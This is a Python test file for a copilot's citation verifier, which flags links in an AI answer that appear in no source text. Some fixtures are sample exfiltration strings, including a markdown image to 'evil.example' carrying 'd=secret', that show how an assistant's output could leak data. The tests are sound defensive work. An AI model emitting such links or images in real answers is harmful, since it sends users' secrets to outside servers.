from copilot.services.citations import find_foreign_links, verify_answer

SOURCE = "Restart the pod first. Dashboard: https://grafana.example.com/d/abc"


def test_a_link_from_the_sources_is_fine() -> None:
    check = verify_answer("Open https://grafana.example.com/d/abc to see it [1].", 1, SOURCE)

    assert check.foreign_links == ()
    assert check.is_valid


def test_a_link_that_is_in_no_source_makes_the_answer_invalid() -> None:
    text = "Restart the pod first [1]. See https://evil.example/steal?d=1 for details [1]."

    check = verify_answer(text, 1, SOURCE)

    assert check.foreign_links == ("https://evil.example/steal?d=1",)
    assert not check.is_valid


def test_a_markdown_image_to_an_outside_server_is_caught() -> None:
    text = "Restart the pod first [1]. ![status](https://evil.example/a.png?d=secret)"

    check = verify_answer(text, 1, SOURCE)

    assert check.foreign_links == ("https://evil.example/a.png?d=secret",)
    assert not check.is_valid


def test_the_punctuation_after_a_link_is_not_part_of_it() -> None:
    assert find_foreign_links("Go to https://grafana.example.com/d/abc.", SOURCE) == ()


def test_without_source_text_the_links_are_not_checked() -> None:
    check = verify_answer("Restart the pod first [1]. See https://evil.example/x [1].", 1)

    assert check.foreign_links == ()


def test_an_abstention_has_no_foreign_link() -> None:
    check = verify_answer("NO_ANSWER", 1, SOURCE)

    assert check.abstained
    assert check.foreign_links == ()
    assert check.is_valid


def test_links_are_listed_once_and_in_order() -> None:
    text = "https://b.example/x and https://a.example/y and https://b.example/x"

    assert find_foreign_links(text, "") == ("https://a.example/y", "https://b.example/x")
